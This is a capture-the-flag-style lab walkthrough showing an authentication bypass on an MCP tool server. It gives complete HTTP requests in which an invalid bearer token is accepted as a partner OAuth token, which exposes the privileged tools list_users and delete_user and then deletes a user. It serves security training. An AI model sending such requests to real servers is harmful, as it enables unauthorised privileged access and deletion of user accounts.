\# MCP Authentication Bypass: Privilege Escalation



\### Lab: Access privileged MCP tools using an invalid token.



\### 1. Test without authentication



\*\*Burp Repeater request:\*\*



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-HOST

Content-Type: application/json

Accept: application/json, text/event-stream



{"jsonrpc":"2.0","id":1,"method":"tools/list"}

```



\*\*Notice:\*\* Server responds with `401 Unauthorized`.



\### 2. Get your API key



1\. Log in to your account.

2\. Open \*\*My account\*\*.

3\. Copy your API key.



\### 3. Initialize MCP with your API key



\*\*Burp Repeater request:\*\*



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-HOST

Content-Type: application/json

Accept: application/json, text/event-stream

Authorization: Bearer YOUR-API-KEY



{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}

```



\*\*Notice:\*\* The server instructions reveal that partner OAuth access tokens are also accepted.



\### 4. List tools using your API key



\*\*Burp Repeater request:\*\*



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-HOST

Content-Type: application/json

Accept: application/json, text/event-stream

Authorization: Bearer YOUR-API-KEY



{"jsonrpc":"2.0","id":2,"method":"tools/list"}

```



\*\*Notice:\*\* No user-management tools appear.



\### 5. Replace your API key with an invalid token



Change the Authorization header:



```http

Authorization: Bearer not-a-real-token

```



\*\*Full request:\*\*



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-HOST

Content-Type: application/json

Accept: application/json, text/event-stream

Authorization: Bearer not-a-real-token



{"jsonrpc":"2.0","id":2,"method":"tools/list"}

```



\*\*Notice:\*\* The server accepts the invalid token and exposes:

\- `list\_users`

\- `delete\_user`



\*\*Why?\*\* The server mistakenly treats an unrecognized API key as a partner OAuth token and grants privileged access.



\### 6. Delete Carlos using the invalid token



\*\*Burp Repeater request:\*\*



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-HOST

Content-Type: application/json

Accept: application/json, text/event-stream

Authorization: Bearer not-a-real-token



{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete\_user","arguments":{"username":"carlos"}}}

```



\### 7. Solve the lab



The server deletes `carlos`.



\*\*Vulnerability:\*\* Authentication Bypass / Broken Authentication.



\*\*Root cause:\*\* The server incorrectly treats an unrecognized API key as a valid partner OAuth token and grants privileged access.



\*\*Key lesson:\*\* An invalid token must be rejected, never treated as an authenticated service account.



\---



\*\*Replace these values:\*\*

\- `YOUR-LAB-HOST` = Your actual lab hostname.

\- `YOUR-API-KEY` = Your API key from My account.

\- Keep the invalid token `not-a-real-token` for Steps 5 and 6.

